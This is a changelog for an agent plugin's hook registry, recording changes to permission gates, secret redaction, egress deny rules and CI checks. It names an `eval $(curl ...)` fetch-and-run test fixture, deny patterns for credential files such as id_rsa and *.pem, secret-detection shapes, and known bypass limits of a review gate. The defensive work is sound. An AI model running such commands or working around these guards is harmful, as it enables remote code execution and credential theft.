(count unchanged, 2026-11-02, #5003): the tool dispatchers are now the DEFAULT, and the "default off" and "NOT in hooks.json" notes in the 2026-10-31 and 2026-11-01 entries above no longer hold. `scripts/build-plugins.sh` writes the shipped `plugins/ork/hooks/hooks.json` as `shippedToolHooks(src/hooks/hooks.json)` (`unified-pretool-hooks.mjs --shipped`): one PreToolUse entry for `pretool/tool-dispatcher`, one PostToolUse entry for `posttool/tool-dispatcher`, every other event copied unchanged. PostToolBatch (`tool-batch-observer`) STAYS in the shipped file; only the opt-in flag variant (`unifiedToolHooks`, the CLI default without `--shipped`) drops it. `src/hooks/hooks.json` stays the per-handler registry. `scripts/spawn-ratchet.mjs` holds the shipped counts by baseline (success 3 per Bash, Edit, Write and Read call, PostToolBatch counted once) and checks its under-3 target against the flag variant (2). Pinned by `src/__tests__/shipped-dispatchers.test.ts`.

(count unchanged, 2026-11-01, #4962 HOLD 6557806212): an `execFileSync` timeout sends SIGTERM and then waits, so a TERM-ignoring child outlasted it. Every sync child-process call reachable from either tool dispatcher now passes `killSignal: 'SIGKILL'` with its timeout (32 calls in 14 files; the scan test requires both), so the bound is a kill the child cannot ignore.

(count 169 to 171, skill-scoped 17 to 19: two frontmatter registrations of one handler, 2026-10-08, #4675, #4678): new `skill/review-post-gate`, a PreToolUse hook in `/ork:review-pr` frontmatter only (Bash|Monitor, and Write|Edit|NotebookEdit|mcp__.*; every MCP tool but the memory server is denied, since a GitHub MCP server holds its own token; not in hooks.json, like the other skill-scoped hooks). The skill posted a review nobody asked for. The GitHub write surface is an allowlist: gh runs only its read verbs, `gh api` only as a plain GET with no field or input flag and no graphql, and any curl, wget or httpie/xh call to a GitHub host is denied. The one write path is `skills/review-pr/scripts/post-review.mjs`, allowed only when the nearest human turn on this tool call's parentUuid chain is the user's `/ork:review-pr` line with `--post` and exactly the PR typed right after the command (a bare number also needs the shell at the session project root, since gh resolves it against the cwd's repo), the call is one plain command (letters, digits, `- _ . / :` and spaces, so no quotes, escapes, globs, `$` or chaining) with no `--repo`, and an approve or verdict post also has `--post-verdict` typed (`lib/review-opt-in.ts`; a line appended to the transcript is off the chain, and a repeated uuid fails closed). Any Bash text or Write path naming `.claude/projects` is denied. It reads no gh auth, so it holds with a full gh login. Known limit: it reads command text, so a renamed copy of the script, a script file, or an in-place transcript edit through a path built at run time is not seen; #4677 removes the write credential. 63 cases.
(count unchanged, 2026-10-10): `pretool/read/tldr-summary` also passes through a Read with `allow_large: true` (CC 2.1.296), which asks for the whole file in one call, so a summary would only add tokens. 1 case added. No registration moved.

(count unchanged at 169, 2026-10-09, #4684): removed `continueOnBlock` from 4 command hooks: PostToolUse Write/Edit `posttool/write/stale-import-detector`, `posttool/write/debt-marker-tracker`, `posttool/check-plugins-drift`, and UserPromptSubmit `prompt/goal-tracker`. CC 2.1.293 and 2.1.295 have the key in the prompt-hook schema and runner only and drop it on command hooks, so nothing changes at runtime. Claude Desktop refused the whole ork plugin for it ("only valid on type 'prompt' hooks"), so Desktop stayed on ork 9.8.0. `tests/unit/test-hooks-json-shipped-schema.sh` now fails on a type-only key on the wrong hook type. No registration moved.

(count unchanged at 169, 2026-10-09, #4689): `lifecycle/ask-fallback-injector` no longer wraps its reminder in a literal `<system-reminder>` tag. CC 2.1.292 escapes that tag in hook output, so the wrapper reached the model as visible markup; the hook now returns plain text as `additionalContext` and CC adds its own wrapper. New `__tests__/system-reminder-emit-guard.test.ts` fails on any handler source that carries the tag in code (comments stripped; `prompt/cache-break-detector` allowed because it only matches the tag in incoming text). No hooks.json registration moved.

(count 169 to 160, skill-scoped 17 to 8, 2026-10-09, #4683): six `context: fork` skills lose their `hooks:` frontmatter, because Claude Code never runs a fork skill's frontmatter hooks (runs 913b0ab4 and c6fae215), so all nine registrations were dead. brainstorm, explore, fix-issue, implement and setup now run each loader as a body step, `echo '{"tool_name":"Bash","tool_input":{}}' | node "${CLAUDE_PLUGIN_ROOT}/hooks/bin/run-hook.mjs" skill/<id>`; implement runs `skill/pattern-consistency-enforcer` once over its changed files in Phase 6 instead of on every Write/Edit. `scripts/validate-registry.mjs` counts a `run-hook.mjs" <id>` body step as reachable (and as a ghost when the id is unregistered) but not as a hook. `skill/plan-context-loader` and its handler are deleted: visualize-plan was its only user and its STEP 0 already runs `scripts/detect-plan-context.sh`, which reports the same branch, base, commits and changed files. Entries-map total 180 to 179. Guard: `tests/skills/structure/test-fork-skills-have-no-hooks.mjs`.

(count 162 to 163, global 152 to 153, 2026-10-09, #4297): Jev route executor observation moved off the PreToolUse hot path. `pretool/skill/skill-tracker` (Skill) is registered `async: true` again; it only writes telemetry and always returns silent success. The Agent observation moved out of the sync `pretool/task/sync-task-dispatcher` into the new `pretool/task/route-observer` (PreToolUse Agent, async 5s), registered in both hooks.json and the pretool entries map, so a blocked Agent attempt is still recorded. Async hook count 108 to 110; entries-map total 180 to 181.

(count unchanged at 169, 2026-10-09, #4633): `lifecycle/pre-compact-task-done-prompt` no longer blocks a manual `/compact`. It blocked at about 90% context, overrode a choice the user had just made, and told them to type the same `/compact` again. A softer one-line notice has no clean channel on PreCompact, because a non-blocking hook's stdout becomes the summarizer's custom instructions (#3321), so the fire path now returns silent success. It still writes the telemetry row (`fired: true`, new `nudgeShown: false`) and the #1476 nudge-outcome marker, so the cooldown and the resolver keep their inputs and the row says the nudge was never shown. Moving the /clear nudge to a surface that fires before the user decides is a follow-up.

(count 171 to 169, skill-scoped 19 to 17, 2026-10-08, #4682): deleted `skill/pr-context-loader` and `skill/review-dimensions-loader`, and their handlers. review-pr was their only user, and on main it ran as `context: fork`, where Claude Code drops a skill's frontmatter hooks, so neither ever ran (runs 913b0ab4 and c6fae215). Running review-pr inline would have turned them on: the PR context loader runs `gh pr view` with no number, which reads the checked-out branch's PR (title, base, head, 1000 characters of body), not the PR under review; the dimensions loader added a second output contract beside the workflow's findings schema (HOLD 6064156428). The skill reads its resolved target itself in Phase 1. Entries-map total 182 to 180.

(count unchanged at 171, 2026-10-01): `prompt/antipattern-warning`'s `materializeAntipatternRules` also skips the project write when any ancestor dir of the project (up to, not including, the filesystem root) holds a byte-identical `.claude/rules/antipatterns.md`. CC loads `.claude/rules` from every ancestor of the session dir, so the 2026-09-24 global-copy check still left one copy per nested project or worktree when the global copy was absent or different; one session on 2026-10-01 loaded four identical copies. A differing ancestor copy still writes, and an identical copy in a sibling dir does not count. 3 cases added. No hooks.json registration moved.

(count unchanged at 171, 2026-10-01): `lifecycle/model-switch-consent` (PreModelSwitch) now warns before a mid-session switch on a warm, large context. claude.dev "Prompt caching is everything" says never to switch models mid-session, since the new model rebuilds the whole cache; `model-switch.jsonl` recorded 113 switches from 2026-08-29 to 2026-09-29, 102 of them above 100k context, about $592 of estimated cache writes, and the telemetry hook only observed them. When `prompt_cache_warm` is true and `context_tokens` exceeds `WARM_CONTEXT_WARN_TOKENS` (100k), an allowed switch returns one `systemMessage` line with the estimated re-cache cost and the way to avoid it. The advice is direction-aware by price tier (haiku < sonnet < opus < fable/mythos): switching up, finishing on the current model is cheaper, or hand off; switching down, sideways or between unknown models, the re-cache write on the new model is the cost, so it suggests only a handoff through a subagent or a fresh session with a short plan. It never asks or denies; the premium-tier ask keeps its own reason, which already quotes the cost, and gets no second line. The warning sits on the sync PreModelSwitch hook, not the async PostModelSwitch telemetry hook, because CC delivers an async `systemMessage` on the next turn, after the cache was paid for. 10 cases added. No hooks.json registration moved.

(count unchanged at 171, 2026-09-28, #4510): `posttool/mcp-output-transform` no longer destroys credential-bearing results. Any truncated `mcp__*` output matching a secret shape (ASIA/AKIA keys, sk-*, GitHub/Slack tokens, JWT, PEM, Bearer) now has its FULL pre-redaction text written to a 0600 file under the session temp dir (`<tmpdir>/claude-session-<sid>/headroom/<hash>.txt`, new `stashSecretResult`/`buildSecretPointer`/`getSessionHeadroomDir` in `lib/headroom-store.ts`), and the truncation banner carries only that path; the emitted head/tail is run through `scrubSecrets` so a credential inside the kept 1200+600 chars is masked as `[REDACTED:credential]` rather than leaked. The path runs unconditionally (not gated on `ORK_HEADROOM_REVERSIBLE`) because the stash file IS the recovery mechanism: lossy truncation had been cutting presigned S3 upload URLs mid `X-Amz-Security-Token`, making `mcp__riverside__media_create_media_upload` unusable (two live incidents 2026-09-27/28). The #2264 reversible-stash secret gate stays as defence-in-depth: a failed 0600 write degrades to lossy, never to the default-perms stash. Secret file content is byte-exact by design, so even a PII-shaped span inside a URL cannot break it. No hooks.json registration moved.

(count unchanged at 171, 2026-09-24): `prompt/antipattern-warning`'s `materializeAntipatternRules` no longer writes the project copy of `.claude/rules/antipatterns.md` when the user-global copy (`$CLAUDE_CONFIG_DIR/rules/`, default `~/.claude/rules/`) is byte-identical. Rules files are not free context: CC injects each copy into every prompt, so one copy per project dir multiplied the same text by the number of dirs a session starts in. The skip applies only when the project copy is absent or already identical; a stale project copy is still refreshed (estate-4 review), and hooks never delete rules files. A missing or differing global copy keeps today's write. Header comment corrected: cached is not free. New export `buildAntipatternsContent()` lets tests place an identical global file, and the identical/exists checks live in `lib/log.ts` as `rulesFileMatches`/`rulesFileExists` so the handler keeps no `node:fs` import (#3917 FH-ready policy). 6 cases added (identical global skips the write, identical project copy untouched, stale project copy refreshed, differing global still writes, no global still writes, a stray identical file outside the config dir does not count). No hooks.json registration moved.

(count unchanged at 171, 2026-09-23, #4217 parts 2 and 3): `posttool/secret-handler` defaults to `ORK_SECRET_HOOK=AUDIT` when unset (was OFF for the #1543 rollout); document the three values in the Troubleshooting env table. `agent/security-command-audit` runs Bash `command` through `redactSecretValues()` before append and prefers `CLAUDE_PLUGIN_DATA/logs/security-audit.log` when set (else project `.claude/logs/`). Registry + `SECURITY.md` wording updated so they no longer imply a working secret-audit layer that shipped dead/off/raw. Part 1 (`redact-secrets` object-shaped Bash `tool_response`) already landed in #4330. No hooks.json registration moved.

(count unchanged at 171, 2026-09-22, sc47 F23/F24): `lifecycle/session-cleanup` gains a 14-day age cap on per-session event dirs. `bin/run-hook.mjs` appends one `hook_triggered` row per invocation to `<project>/.claude/memory/sessions/<id>/events.jsonl` (and session-tracker may also write under `CLAUDE_PLUGIN_DATA/sessions`); nothing removed those dirs before, so the tree grew for the life of the checkout. Retention rather than dropping the writer, because `hook-timing.jsonl` is not the same row (project hash `pid`, no session/user id), and `loadSessionEvents()` then `generateSessionSummary()` still consume events.jsonl. Sweep both roots, exact session-id match only, never the ending session, skip dirs with no readable events.jsonl. `bin/stop-uncommitted-check.mjs` (F24) switches from shell `execSync('git ...')` to `execFileSync('git', ['--no-optional-locks','status','--porcelain'], { timeout: 5000 })` and drops the redundant `git rev-parse` probe; stays SYNC in hooks.json because an async Stop `systemMessage` only lands on a next turn that may never exist. Deliberately not `-uno` (untracked is part of the warning contract). No hooks.json registration moved.

(count unchanged at 171, 2026-09-18, #4233 Jev routing seam): `prompt/executor-route-nudge` gains the Jev routing seam behind `ORK_ROUTE_JEV` (off by default; `shadow` records, `steer` names the executor at or above `ORK_ROUTE_JEV_FLOOR`, default 0.5). The seam lives in `lib/route-judgment.ts` (request, redactor ported from the expect lane's `jev_shadow.py` and extended with emails, Israeli phones, nine digit ids, `op://` refs and `clients/` directory names, egress scan in raw and decoded forms, daily token budget plus a 24 h trip on 402 or 429, one 0600 `jev-route.jsonl` record per build-shaped prompt with no prompt text) and `lib/route-classes.ts` (the nineteen classes shared with hq-ext and their executor map; ops classes and the two never-steered classes map to nothing). The handler owns no transport: the seam is injected through a `deps` argument, `shadow` fires the async call and lets the process stay alive for it as the session category lane does, `steer` blocks on a child node process because the dispatcher is synchronous. With the flag unset the handler's behaviour and text are unchanged. No hooks.json registration moved.

(count unchanged at 171, 2026-09-12, plugin eval pilot): `prompt/visual-style-nudge` narrowed and its message rewritten. Measured with `claude plugin eval --ablation with-without` (agent claude-sonnet-5, judge claude-opus-5, 9 cases): two should-not-fire cases scored LOWER with the plugin than without it, -40 on "explain the difference between rebasing and merging" (50 lines of double-line boxes and emoji headers) and -20 on "in one paragraph, explain what a feature flag kill switch is" (three box-framed sections and a bar meter), the second with zero Skill calls, so the hook was the only plugin surface in play. Two causes. `IMPLICIT_SHAPE_RE` fired on `explain`, `summarise` and `walk me through`, which are prose asks; those three are removed and `versus`, `vs`, `difference between` are added, since a comparison is a shape. A new `PROSE_ASK_RE` (`in one sentence|paragraph`, `briefly`, `explain how|what|why`, `define`) silences the implicit path outright; an EXPLICIT ask (`ascii`, `draw`, `vis`) still overrides it. The injected message said "not prose paragraphs", which contradicts rule 2 of `rules/visual-style.md` (prose first, the visual supports the answer); it now restates that rule and the 12-line, 40% budget, and says a conceptual explanation gets no visual. Tests 13 -> 17: the four eval prompts are pinned as silent, a genuine comparison still fires with the new message text asserted, an explicit ask overrides the prose guard, and the existing throttle and delta-skip cases are unchanged. No hooks.json registration moved.

(count unchanged at 171, 2026-09-06, #3951): `posttool/mcp-output-transform` gains `ORK_MCP_REDACT_EXEMPT_TOOLS`, a per-tool exemption from Phase 1 PII redaction. `EMAIL_RE` and `PHONE_RE` are shape-based, and some identifiers are PII-shaped by construction: a WhatsApp JID is `<digits>@c.us` (email-shaped) and a linked-device id is `<digits>@lid` (phone-shaped). Since #2552 the hook has redacted every `mcp__*` result with no exemption of any kind, so a messaging server's own session-status tool had its OWN account id rewritten before the model ever saw it, and a protocol that must target the account's own chat (self-chat, never a hardcoded number) could not resolve its target at all. Measured live on alpha.85, 2026-09-06: `whatsapp_session_status` returned `me.id = "[REDACTED_EMAIL]"`, `lid = "15[REDACTED_PHONE]@lid"`; the new unit suite reproduces exactly that string on the pre-fix source. The env var is a comma-separated list of FULL tool names (`mcp__<server>__<tool>`), read at call time so it can flip within a session, parsed into a `Set` and matched EXACTLY: a tool whose name is a prefix of an exempt entry is not exempt, and neither is one that extends it, so exempting one status tool can never silently exempt a whole server. Scope is deliberately narrow: Phase 2 truncation is untouched (an exempt tool is still truncated, and the reversible-stash path is unchanged), every non-exempt tool on the same server still redacts, and the default (unset) behaviour is byte-identical to before. The trade-off is stated rather than hidden: the exemption is per tool, not per field, so a real email inside an exempt tool's result is passed through too, which is why the operator opts in one tool name at a time. 11 unit cases in `src/__tests__/posttool/mcp-output-transform.test.ts`; 5 fail on main (the exemption assertions) and 6 pass on both (the controls: non-exempt sibling still redacts, prefix and extension not exempt, unset env unchanged, whitespace-only list exempts nothing). The suite's `beforeEach` now also deletes `ORK_MCP_REDACT_EXEMPT_TOOLS`, the #2302 ambient-env isolation applied to the new flag, so an operator who arms it globally does not turn the redaction tests above into passthrough assertions. No hooks.json registration moved.

(count unchanged at 171, 2026-09-06, #3353 register residue): `lifecycle/sweep-stale-worktrees` narrowed. The sibling `<repo>-*` scanning branch (`sweepStaleSiblings`) walked the PARENT directory of the repo on every SessionStart looking for the layout #3319 retired; deleted, together with the `$HOME`/filesystem-root guards that only existed because of it. The hook keeps the `.worktrees/<name>/` shell sweep and the `worktree-pending` marker sweep and no longer reads anything outside the project directory; a test pins that a stale empty sibling survives. `posttool/heartbeat` was NOT removed, against the register row that called `last_heartbeat` dead: the row was corrected instead (the registrar's 24h crash sweep and the socket-less peer fallback both read the column).

(count 172 -> 171, 2026-09-06, #3353): `pretool/settings-override-resolver` deleted together with the `settings_overrides` table it read (forward migration `005-drop-unused-tables.sql`, which also drops `locks` and `worktree_links`; 001 is never edited). The audit in #3328 read "0 rows ever" as dead code; it was an unused feature with a live read: the resolver rode the only `matcher: null` PreToolUse block and on every tool call spawned node, SELECTed a table that has never held a row (3,085 session rows accumulated, nothing deletes one, so CASCADE never fired), and wrote `~/.claude/state/orchestkit/<sid>/active-overrides.json`, a file with zero readers in the repo. Measured on 2026-09-06 with the real `run-hook.mjs` against a scratch HOME (n=25): 46 ms per call. The webhook-forwarder that shares that block is untouched (the #3315 trap). Also gone: `lib/settings-override.ts`, both unit tests, the `DELETE FROM locks` GC line in `session-registrar` `sweep()` and its test, and the `tests/security/test-sqlite-injection.sh` exact-schema assertion now lists two tables plus the view. Entries-map total 183 -> 182; async 110 -> 109. `sessions` stays: it is the enforced-FK parent of `skill_invocation`. `posttool/heartbeat` also stays, against the register row that called `last_heartbeat` dead: the registrar's 24h crash sweep reads that column (`sweep()`), so the hook is its only post-insert writer, and the register row was corrected instead.

(count unchanged at 172, 2026-09-04, #3917 FH-ready handler policy): no hook changed; a gate did. Claude Code is designing Function Hooks (anthropics/claude-code#91870): in-process `($, e, next)` middleware with no ambient fs or network, every side effect through `$`. New handlers under `src/hooks/src/` (excluding `lib/`, `entries/`, `types.ts`, tests) may no longer import `node:fs` or `node:child_process` or call `fetch` directly; I/O comes through `HookContext` (#3386) or an injected `deps` object, so the same handler runs behind `run-hook.mjs` today and behind a `$`-backed context if FH ships. `scripts/fh-ready-check.mjs` runs in ci.yml beside `validate-registry.mjs`; the 111 existing offenders are grandfathered by path in `scripts/fh-ready-baseline.json`, a ratchet that only shrinks (a stale entry fails the gate too). `src/__tests__/fh-output-cap.test.ts` asserts no static payload exceeds half of the additionalContext cap (CC 2.1.258 truncates at 8000 chars / 200 lines, silently and mid-word, per issuecomment-5532305564 on that issue) and lists the 37 handlers that build context from files at runtime. Rule text in `.claude/rules/hooks-development.md`.

(count unchanged at 172, 2026-09-02, #3867 channel 1 deleted): `src/hooks/src/cli/generate-http-hooks.ts` and the `generate:http-hooks` npm script are gone, closing the EPIC A (#3306) child the 2026-09-01 legacy-debris sweep filed instead of drive-by deleting. The CLI was DEPRECATED since #1861 with a `warnDeprecated()` banner on every run, and `hooks.json` has shipped zero `type:"http"` entries for its whole life, but it was not zero-ref: the npm script, the `lifecycle/hook-token-check` header (which credited `scripts/generate-http-hooks` for the entries it scans), the configure skill (`SKILL.md` Step 10 plus `references/http-hooks.md`), the setup skill (`SKILL.md` Phase 9, `references/configure-wizard.md` Step 6, `references/telemetry-setup.md`, `rules/telemetry-consent-gate.md`) and the doctor `version-compatibility.md` row all named it, re-derived at execution time with `git grep`, not from the issue's list. Every doc now routes streaming through the one surviving channel, the HMAC-signed `lib/http-sink` activated by `webhookUrl` in `.claude/orchestration/config.json` plus `ORCHESTKIT_HOOK_TOKEN`; the setup and configure wizards lose the "Full streaming" versus "Summary only" split, which only existed because channel 1 did. `hook-token-check` itself is unchanged in behaviour: it keeps scanning both `settings.local.json` files for `type:"http"` entries referencing the token, because entries a pre-#3867 install generated outlive the generator, and its header now says so. `warnDeprecated` had no other caller and dies with the file. No test imported the CLI (its exports were never covered). Count unchanged: no hooks.json registration moved.

(count unchanged at 172, 2026-09-02, #3578 hook bundles become release-owned): no hook changed; the artifact policy did. Every hooks PR committed the regenerated `src/hooks/dist/*.mjs` + `bundle-stats.json` and their `plugins/ork/hooks/dist/` mirror, and because a bundle is a whole-file rewrite, any two PRs touching any two hooks conflicted on the same four files. A conflicting PR has no merge ref, so GitHub fires no `pull_request` event and runs no CI (measured on #3570: 14 runs on the mergeable head, 0 on the conflicting one, `pull_request_target` still 2). Measured over the 30 days before this change: 88 of 372 commits on main touched the bundles. From now on feature PRs never commit them: ci.yml's Build drift roster excludes both dist paths and a new required step "Check hook bundles are release-owned" fails a PR whose merge ref changes them against the base; `skill-autobuild.yml`'s heal roster excludes them; `bin/git-hooks/pre-commit` section 9 refuses them staged (`ORK_DIST_COMMIT=1` for automation); `bump-version.sh` no longer stages them. The single writer is `release-please.yml`'s new step "Rebuild hook bundles on the release PR": on every push to main it checks out the bot-authored release branch, refuses to build unless the branch differs from `origin/main` only in release-owned paths (so no branch code runs with the App token in scope; the token is also stripped from the build env), runs `npm ci` + `npm run build`, and commits `chore(dist): rebuild hook bundles for the release (#3578)` when the bundles moved. On the release PR the same ci.yml step flips meaning and requires the bundles to equal a fresh build, so a release can never ship stale bundles: the bot step is best-effort, the gate is required. Consequence to know: between releases, main's committed bundles are stale relative to `src/hooks/src` by design; every CI job already builds from source before testing (`install-hooks-deps: 'true'`), and installs pin release tags, which are exactly the commits that carry fresh bundles.

The registry's change history used to accumulate inside the `description` field of `hooks.json`, which made the count unreadable and the JSON diff-hostile. The field now carries only the stamped count line; history continues here.

(count unchanged at 172, 2026-09-01, budget guard goes advisory-only): `pretool/write-edit/context-file-budget-guard` no longer answers `ask` in any permission mode; the #3741 bypass-mode advisory is now the only behaviour. Trigger, measured the same day: both this machine's MEMORY.md indexes sat over the 17,408 B budget (orchestkit 24,202 B, 200 B short of the ceiling where CC stops loading the index at all; hq-ext 23,163 B), both lanes ran in auto mode, and since CC 2.1.211 a hook's `ask` wins over auto mode, so every handoff write in every lane raised a permission dialog. The opinion ("trim the index") is one the model can act on itself, so it is delivered as `additionalContext` through the dispatcher ("not asking, advising: this Write puts MEMORY.md at X KB ... run /ork:memory dream (index-budget)"); `isBypassMode` and `outputAsk` leave the file. Consumers moved with it: probe `write-memory-budget-ask` is now `write-memory-budget-advisory` (trip -> `context`), `sync-write-edit-dispatcher-verdicts.test.ts` asserts the dispatcher carries the advisory and never a decision (its ask-carry merge keeps working but has no live write-edit producer left), `bypass-mode-ask-gate.test.ts` keeps the guard as a negative pin (does not ask in default mode either). Same day the orchestkit index was compacted with `index-budget.mjs --entry-days 14 --handoff-days 5 --apply`: 24,202 -> 17,346 B, 97 indexed + 210 archived, invariant OK.

(count unchanged at 172, 2026-09-01, legacy-debris sweep): four dead or mislabeled remnants the #3835 purge never covered, found by an outside-in reachability sweep. DELETED: the `@deprecated` no-op `profileInjector()` stub and its `entries/prompt.ts` map slot (no hooks.json entry existed; the real work is `materializeProfileRules()` from `lifecycle/sync-session-dispatcher` at SessionStart, unchanged), the CC < 2.1.88 relative-path compat branch in `permission-denied/project-write-retry.ts` (the floor is 2.1.251; `file_path` is guaranteed absolute), and the legacy `name` worktree-slug field on `HookInput` (WorktreeCreate is not a registered event and no production reader existed). CORRECTED: `entries/prompt.ts` labeled `prompt/thrash-detector` "Legacy... not in hooks.json" while it is registered on UserPromptSubmit, an inverted comment that misled this sweep's own explorer; and this changelog's wave-3 entry said "hence 176 -> 175" in its body against a "175 -> 174" heading (the body figure was wave 2's). NOT deleted, filed as #3867 (EPIC A #3306 child): the deprecated `cli/generate-http-hooks.ts`, which still has entry points (package.json script, doc references). Count unchanged: no hooks.json registration moved. `skill/cross-instance-test-validator` now skips session-edited files outside the project dir before candidate generation (`isUnderProject`). Previously a `/tmp` scratch script recorded in edit-history was validated as repo source: `ancestorsOf` never reaches a projectDir that is not an ancestor, walks to the filesystem root, and the Stop block demanded a doubled-slash `//tests/...` test file, firing exactly when a session does scratch work outside the repo (seen 2026-08-31 during the #3835 rebase surgery). In the same change the "legacy single-file dispatch" branch (reading `tool_input.file_path` + `content`) is DELETED, not hardened: the hook is registered once, on Stop (`hooks.json`), the only entries map carrying it is `entries/skill.ts`, and a Stop payload never carries `tool_input.file_path` (the #3804 rewrite exists because of that). The branch was green-tested dead code, the #959/#3801 shape; its three unit cases go with it, replaced by two #3844 controls (outside-project file yields zero findings; an outside-project file does not mask a real in-project finding). Count unchanged: a branch died, not a registration. `pretool/bash/dangerous-command-blocker` and `pretool/bash/git-validator` deleted. The blocker's DENY patterns are `Bash()` deny rules in the operator payload (every one except the three SQL substrings, inexpressible as rules, loss accepted); its ASK tier (git reset --hard, git clean -fd, git stash drop, force-push to non-protected branches, git checkout ., terraform destroy, sudo) is gone, loss accepted, CC's own permission prompt covers those shapes generically. git-validator's protected-branch deny re-homes to the force-push deny rules plus origin branch protection; its branch-naming and commit-format lints go with it (a JSON rule cannot read the current branch). The count moves 174 -> 172 because two skills declared these hooks in their `hooks:` frontmatter (`commit`, `security-patterns`); both blocks are removed. Runner tests that drove the blocker as a FIXTURE (`run-hook-rewake`, `run-hook-verdict-telemetry`, `run-hook-stdin-timeout`, `input-validation`) now drive `network-egress-guard`'s DENY tier, the surviving Bash deny, with `eval $(curl ...)`; `test-permission-mode-matrix.sh` keeps its load-bearing property ("a deny holds in EVERY permission mode") on the same fixture. Seven security shell files that asserted the blocker's contract are rewritten: four as #3807-shaped tripwires (`test-command-injection`, `test-line-continuation-bypass`, `test-input-validation`, `test-compound-commands`: hook absent, every denied pattern in the payload, canary probe wired into CI; declared STATIC_ONLY in the mutation gate with their reason), three re-pointed to the egress guard (`test-permission-mode-matrix`, `test-additional-security` sections 3/4/6/7/8, `test-unicode-attacks` sections 3/4). Probes: `bash-catastrophic-rm-deny` became `bash-remote-exec-deny`; `bash-force-push-ask` and `bash-pipe-to-shell-deny` retired. `sync-bash-dispatcher`'s roster and ordering comments rewritten to the surviving members. With this wave the purge (#3835) is complete: 29 live blocking hooks audited, 16 deleted across four waves, the KEEP set documented in `shared/rules/cc-native-first.md`.

(count 175 -> 174, 2026-08-31, #3835 purge wave 3): the security baseline changes, then two guards go. First, in its own reviewed commit, `dangerous-command-blocker`, `file-guard` and `git-validator` leave `src/hooks/src/lib/security-hooks-registry.ts` (6 -> 3), the P0 priority table and the runner's un-disableable set: their opinions are `permissions.deny` rules in the OPERATOR's settings scope (setup phase 3.6 writes them with consent, doctor audits them, `tests/ci/restricted-smoke/probe-permission-deny.sh` gates them in CI), which CC enforces even under `--dangerously-skip-permissions`; a plugin settings.json cannot carry them, so "un-disableable hook" was never the strongest guarantee available. Then `pretool/write-edit/file-guard` (its PROTECTED_PATTERNS ported to payload v2 as `Edit()`/`Write()` deny rules for credentials.json, secrets.json, *.pem, private.key, id_rsa, id_ed25519, .husky/, before deletion) and `pretool/read/credential-read-guard` (the one hooks.json entry in this wave, hence 175 -> 174, matching this entry's heading; an earlier revision of this sentence said 176 -> 175, which was wave 2's move, fixed 2026-09-01; it existed precisely because plugin-shipped `Read()` rules were inert, and it goes now that the operator-scope delivery exists and is probed) are deleted. The four security shell files that asserted file-guard's contract (`test-path-traversal.sh`, `test-symlink-attacks.sh`, `test-unicode-attacks.sh` section 2, `test-additional-security.sh` probes) are rewritten in the #3807 tripwire shape: the hook must stay gone AND every pattern it denied must remain in the payload, with the CI canary probe named as the native layer's watchdog; the full old contracts are in git history at the commit before this one. Entries-map 197 -> 195 on this branch; probes 18 -> 16 (`write-file-guard-oversize-ask`, `read-credential-file-deny` retired).

(count 176 -> 175, 2026-08-31, #3835 purge wave 2): the ask storm ends. `pretool/bash/network-egress-guard` loses its whole ASK tier (staged download-then-run, uploads and nc/scp/rsync to non-allowlisted hosts): it had stood down behind an enforced sandbox since #3808, and the operator ordered the tier deleted outright, its opinion re-homed to `sandbox.network.allowedDomains/deniedDomains` in the operator scope (setup phase 3.6 writes it with consent, doctor audits it). The DENY tier (executing fetched bytes) stays and is now posture-independent by test. Deleted with it: `pretool/cron-guard` (the one hooks.json entry in this wave, hence 176 -> 175; a CI settings scope says `deny: ["CronCreate"]` natively), `pretool/task/team-size-gate` and `agent/restrict-bash` (agent `tools:`/`disallowedTools` frontmatter plus the `--restricted` CI lane; the load-bearing ordering comment in `sync-bash-dispatcher` that anchored on restrict-bash is rewritten), and `pretool/bash/pre-commit-quality-runner` (a PreToolUse hook running tsc/eslint on every `git commit` is a git hook's job; the repo already ships `bin/git-hooks/`, and CI runs the same checks). `tests/security/test-egress-guard.sh` pins the four former asks as abstain, so a revived tier fails there. Entries-map total 197 -> 194 on this branch (188 once wave 1 is also on main); probes 18 -> 17 (`cron-guard` probe retired). This is the wave that removes the "Yes or No every few minutes" both users reported on 2026-08-31.

(count unchanged at 176, 2026-08-31, #3835 purge wave 1): six blocking sub-hooks deleted per the drift register (`shared/rules/cc-native-first.md`, purge rows; evidence `docs/audits/hook-divergence-purge-2026-08-31.md`). `pretool/bash/compound-command-validator` (CC decomposes compound commands per segment itself; the deliberately-retired coverage is recorded inside `tests/security/test-compound-commands.sh`), `pretool/bash/agent-browser-safety` (URL policy re-homed to `sandbox.network` in the operator scope; the advisory dispatcher's phase 2 block removed), and the four agent safety checks `agent/block-writes`, `agent/ci-safety-check`, `agent/deployment-safety-check`, `agent/migration-safety-check`. The four were first called dead (only `entries/agent.ts` was checked); the typecheck refuted that: `pretool/task/unified-agent-safety-dispatcher` fanned them out on the Task matcher. Corrected verdict, same outcome: their native home is agent `tools:`/`disallowedTools` frontmatter plus the `--restricted` CI lane. The hooks.json count is unchanged because all six were dispatcher sub-hooks; the entries-map total moved 197 -> 191 (`split-bundles.test.ts:481`). Probes 18 -> 17 (`compound-herestring-ask` retired). Also in this PR: `tests/security/test-egress-guard.sh` pins `ORK_SANDBOX_ENABLED=false`, because on a machine whose USER scope enables `sandbox.network` the #3808 stand-down correctly turns the ask cases into abstain and the file failed for machine-local reasons (found in a worktree, which has no project-scope settings to mask the operator's user scope).

(count unchanged at 176, 2026-08-31, #3741): `pretool/write-edit/context-file-budget-guard` no longer goes silent in bypass mode. Its early return on `isBypassMode()` was reasoned as "an ASK with nobody to ask is noise", but the sessions that write MEMORY.md most are the long autonomous bypass-mode ones, and measured on this machine six projects sat at or over the 17,408 B budget with no signal at all (this repo's index: 22,234 B, 127.7%). In bypass mode the guard now never asks and instead returns advisory context through `outputPreToolAdvisory` ("bypass mode, not asking: this Write puts MEMORY.md at X KB, Y KB over the Z KB budget. Trim, or run /ork:memory dream (index-budget) before writing more"); context is the only channel that reaches the model there, since `sync-write-edit-dispatcher` merges `additionalContext` and drops `systemMessage` (the #3801 class). The header's "~24 KB hard read limit" is now stated as unmeasured (two probes read past it). Paired skill-side change in the same PR: dream's rebuild invariant is now two-file (`indexed(MEMORY.md) + indexed(MEMORY-ARCHIVE.md) == files_on_disk`, disjoint, exact-case links, one trailer), a new STEP 5.5 runs `skills/dream/scripts/index-budget.mjs` (report by section, entries over 400 chars, rule-based demotion proposals: Handoffs older than 7 days, Feedback/Project older than 30 days, never hub_/Policy/user_/modified within 7 days; `--apply` behind dream's ask gate with `.MEMORY.md.prev` rotation and a re-verified invariant), and the stale "200 lines" rule is gone. 